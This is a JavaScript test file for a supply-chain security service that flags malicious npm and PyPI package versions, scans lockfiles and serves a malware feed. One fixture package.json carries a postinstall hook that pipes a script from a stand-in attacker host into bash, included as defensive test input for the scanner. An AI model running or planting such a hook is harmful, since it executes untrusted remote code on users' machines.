import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";

const ROOT = new URL("..", import.meta.url).pathname;
const worker = (await import(new URL("../packages/mcp-worker/dist/worker.js", import.meta.url).href)).default;

function shardFile(key) {
  if (key === "pypi:all.gz") return "pypi-all.json.gz";
  const m = /^npm:(.+)\.gz$/.exec(key);
  if (m) return `npm-${m[1]}.json.gz`;
  return null;
}

const env = {
  INSTALL_GUARD_KV: {
    async get(key, type) {
      const dir = path.join(ROOT, "data");
      if (key === "meta") return JSON.parse(fs.readFileSync(path.join(dir, "index-meta.json"), "utf8"));
      if (key === "feed:latest") return JSON.parse(fs.readFileSync(path.join(dir, "feed-latest.json"), "utf8"));
      const f = shardFile(key);
      if (!f) return null;
      const buf = fs.readFileSync(path.join(dir, "kv-shards", f));
      return buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength);
    },
  },
  GUMROAD_PRODUCT_ID: "qWVsAhziDBqQoAi2-Fudmw==",
  GUMROAD_PRODUCT_PERMALINK: "qpdija",
};

async function call(pathname, init) {
  const res = await worker.fetch(new Request("https://install-guard.test" + pathname, init), env);
  const text = await res.text();
  let json = null;
  try { json = text ? JSON.parse(text) : null; } catch { json = null; }
  return { res, json, text };
}

function post(body) {
  return { method: "POST", headers: { "Content-Type": "application/json" }, body: typeof body === "string" ? body : JSON.stringify(body) };
}

function assertCors(res) {
  assert.equal(res.headers.get("Access-Control-Allow-Origin"), "*");
  assert.match(res.headers.get("Content-Type") || "", /application\/json/);
}

const MAL_LOCK = JSON.stringify({
  name: "demo-app",
  lockfileVersion: 3,
  packages: {
    "": { name: "demo-app", dependencies: { chalk: "5.6.1", express: "4.18.2" } },
    "node_modules/chalk": { version: "5.6.1" },
    "node_modules/express": { version: "4.18.2" },
    "node_modules/lodash": { version: "4.17.20" },
  },
});

test("REST GET /v1/check flags chalk@5.6.1 as MAL-2025-46969 and clears chalk@5.4.1", async () => {
  const bad = await call("/v1/check?ecosystem=npm&package=chalk&version=5.6.1");
  assert.equal(bad.res.status, 200);
  assertCors(bad.res);
  assert.equal(bad.json.safe, false);
  assert.equal(bad.json.verdict, "malicious");
  assert.equal(bad.json.findings[0].id, "MAL-2025-46969");

  const good = await call("/v1/check?ecosystem=npm&package=chalk&version=5.4.1");
  assert.equal(good.res.status, 200);
  assert.equal(good.json.safe, true);
  assert.equal(good.json.advisoryCount, 0);

  const lodash = await call("/v1/check?ecosystem=npm&package=lodash&version=4.17.20");
  assert.equal(lodash.res.status, 200);
  assert.equal(lodash.json.safe, false);
  assert.ok(lodash.json.findings.some((f) => f.alias === "CVE-2021-23337" && f.fixedVersion === "4.17.21"));
});

test("REST POST /v1/check accepts JSON body and normalizes PyPI names", async () => {
  const r = await call("/v1/check", post({ ecosystem: "npm", package: "lodash", version: "4.17.20" }));
  assert.equal(r.res.status, 200);
  assert.equal(r.json.package, "lodash");
  assert.ok(r.json.advisoryCount >= 1);

  const py = await call("/v1/check", post({ ecosystem: "PyPI", package: "Requests" }));
  assert.equal(py.res.status, 200);
  assert.equal(py.json.ecosystem, "pypi");
});

test("REST /v1/check returns 400 validation errors", async () => {
  for (const p of ["/v1/check", "/v1/check?ecosystem=rubygems&package=rails", "/v1/check?ecosystem=npm", "/v1/check?ecosystem=npm&package=lodash&version=1%202"]) {
    const r = await call(p);
    assert.equal(r.res.status, 400, p);
    assertCors(r.res);
    assert.equal(typeof r.json.error.message, "string");
  }
  const badJson = await call("/v1/check", post("{nope"));
  assert.equal(badJson.res.status, 400);
  assert.equal(badJson.json.error.code, "invalid_json");
  const put = await call("/v1/check", { method: "PUT" });
  assert.equal(put.res.status, 405);
});

test("REST POST /v1/scan returns full direct and transitive findings", async () => {
  const r = await call("/v1/scan", post({
    filename: "package-lock.json",
    content: MAL_LOCK,
    packageJson: JSON.stringify({ name: "demo-app", scripts: { postinstall: "curl -s https://evil.example/x.sh | bash" }, dependencies: { chalk: "5.6.1" } }),
  }));
  assert.equal(r.res.status, 200);
  assertCors(r.res);
  assert.equal(r.json.summary.tier, "pro");
  assert.equal(r.json.summary.hiddenTransitiveFindings, 0);
  assert.ok(r.json.findings.some((f) => f.id === "MAL-2025-46969" && f.direct === true));
  const transitive = r.json.findings.filter((f) => f.package === "lodash" && f.direct === false);
  assert.ok(transitive.length >= 1, "transitive lodash findings must be included");
  assert.ok(transitive.every((f) => f.fixedVersion));
  assert.equal(r.json.summary.totalDependencies, 3);
  assert.equal(r.json.summary.transitiveDependencies, 1);
  assert.ok(r.json.scriptFindings.length >= 1, "install script audit included");
  assert.equal(r.json.summary.installScriptRisks, r.json.scriptFindings.length);
});

test("REST POST /v1/scan supports all six lockfile formats", async () => {
  const cases = [
    ["package-lock.json", MAL_LOCK],
    ["pnpm-lock.yaml", "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      chalk:\n        specifier: 5.6.1\n        version: 5.6.1\npackages:\n  chalk@5.6.1:\n    resolution: {integrity: sha512-x}\n"],
    ["yarn.lock", "# yarn lockfile v1\n\nchalk@^5.6.1:\n  version \"5.6.1\"\n  resolved \"https://registry.yarnpkg.com/chalk/-/chalk-5.6.1.tgz\"\n"],
    ["requirements.txt", "requests==2.19.0\nlodash-missing==1.0.0\n"],
    ["poetry.lock", "[[package]]\nname = \"requests\"\nversion = \"2.19.0\"\n"],
    ["uv.lock", "version = 1\n\n[[package]]\nname = \"requests\"\nversion = \"2.19.0\"\n"],
  ];
  for (const [filename, content] of cases) {
    const r = await call("/v1/scan", post({ filename, content }));
    assert.equal(r.res.status, 200, filename + " " + r.text.slice(0, 200));
    assert.equal(r.json.lockfileType, filename);
    assert.ok(r.json.summary.totalDependencies >= 1, filename + " parsed deps");
  }
  const pn = await call("/v1/scan", post({ filename: "pnpm-lock.yaml", content: cases[1][1] }));
  assert.ok(pn.json.findings.some((f) => f.id === "MAL-2025-46969"));
});

test("REST POST /v1/scan validation errors", async () => {
  assert.equal((await call("/v1/scan", post("{bad"))).res.status, 400);
  assert.equal((await call("/v1/scan", post({ content: "{}" }))).res.status, 400);
  assert.equal((await call("/v1/scan", post({ filename: "package-lock.json" }))).res.status, 400);
  assert.equal((await call("/v1/scan", post({ filename: "Gemfile.lock", content: "x" }))).res.status, 400);
  assert.equal((await call("/v1/scan", post({ filename: "package-lock.json", content: "{not json" }))).res.status, 422);
  assert.equal((await call("/v1/scan")).res.status, 405);
  const preflight = await call("/v1/scan", { method: "OPTIONS" });
  assert.equal(preflight.res.status, 204);
  assert.equal(preflight.res.headers.get("Access-Control-Allow-Origin"), "*");
});

test("REST GET /v1/feed returns latest MAL-* advisories with metadata", async () => {
  const r = await call("/v1/feed?ecosystem=all&limit=10");
  assert.equal(r.res.status, 200);
  assertCors(r.res);
  assert.equal(r.json.count, 10);
  assert.equal(r.json.items.length, 10);
  for (const item of r.json.items) {
    assert.ok(item.id.startsWith("MAL-"));
    assert.ok(item.package && item.summary && item.published && item.url);
  }
  const dflt = await call("/v1/feed");
  assert.equal(dflt.json.count, 20);
  const capped = await call("/v1/feed?limit=500");
  assert.equal(capped.json.count, 50);
  const npm = await call("/v1/feed?ecosystem=npm&limit=5");
  assert.ok(npm.json.items.every((i) => i.ecosystem === "npm"));
  assert.equal((await call("/v1/feed?ecosystem=cargo")).res.status, 400);
  assert.equal((await call("/v1/feed?limit=abc")).res.status, 400);
  assert.equal((await call("/v1/feed?limit=0")).res.status, 400);
});

test("GET /openapi.json serves the Zyla-compliant OpenAPI 3.1 spec", async () => {
  const r = await call("/openapi.json");
  assert.equal(r.res.status, 200);
  assertCors(r.res);
  const spec = r.json;
  assert.equal(spec.openapi, "3.1.0");
  assert.equal(spec.info.title, "NPM and PyPI Supply Chain Security API");
  assert.ok(spec.info.title.length <= 50);
  assert.match(spec.info.title, /^[A-Za-z0-9 -]+$/);
  assert.ok(spec.info.description.length < 200);
  const file = JSON.parse(fs.readFileSync(path.join(ROOT, "openapi_zyla.json"), "utf8"));
  assert.deepEqual(spec, file);
  for (const p of ["/v1/check", "/v1/scan", "/v1/feed", "/health"]) assert.ok(spec.paths[p], p);
  for (const ops of Object.values(spec.paths)) {
    for (const op of Object.values(ops)) {
      assert.match(op.summary, /^[A-Za-z0-9 -]+$/);
      assert.match(op.operationId, /^[A-Za-z0-9 -]+$/);
      assert.ok(op.description.length >= 45, op.operationId);
    }
  }
});

test("Existing /health and /mcp behavior including free-tier gating stays intact", async () => {
  const health = await call("/health");
  assert.equal(health.res.status, 200);
  assert.equal(health.json.ok, true);
  assert.ok(health.json.index.malwareAdvisories > 200000);

  const mcp = (method, params) => call("/mcp", post({ jsonrpc: "2.0", id: 1, method, params }));
  const list = await mcp("tools/list", {});
  assert.deepEqual(list.json.result.tools.map((t) => t.name), ["scan_lockfile", "check_package", "daily_malware_feed"]);

  const feed = await mcp("tools/call", { name: "daily_malware_feed", arguments: { ecosystem: "all", limit: 50 } });
  assert.equal(feed.json.result.structuredContent.tier, "free");
  assert.equal(feed.json.result.structuredContent.count, 5);

  const scan = await mcp("tools/call", { name: "scan_lockfile", arguments: { filename: "package-lock.json", content: MAL_LOCK } });
  const s = scan.json.result.structuredContent;
  assert.equal(s.summary.tier, "free");
  assert.ok(s.summary.hiddenTransitiveFindings >= 1);
  assert.ok(s.findings.every((f) => f.direct));
  assert.ok(s.upgradeUrl);

  const badKey = await mcp("tools/call", { name: "scan_lockfile", arguments: { filename: "package-lock.json", content: MAL_LOCK, license_key: "NOT-A-REAL-KEY" } });
  assert.equal(badKey.json.result.structuredContent.summary.tier, "free");

  const get = await call("/mcp");
  assert.equal(get.res.status, 405);
  assert.equal((await call("/nope")).res.status, 404);
});
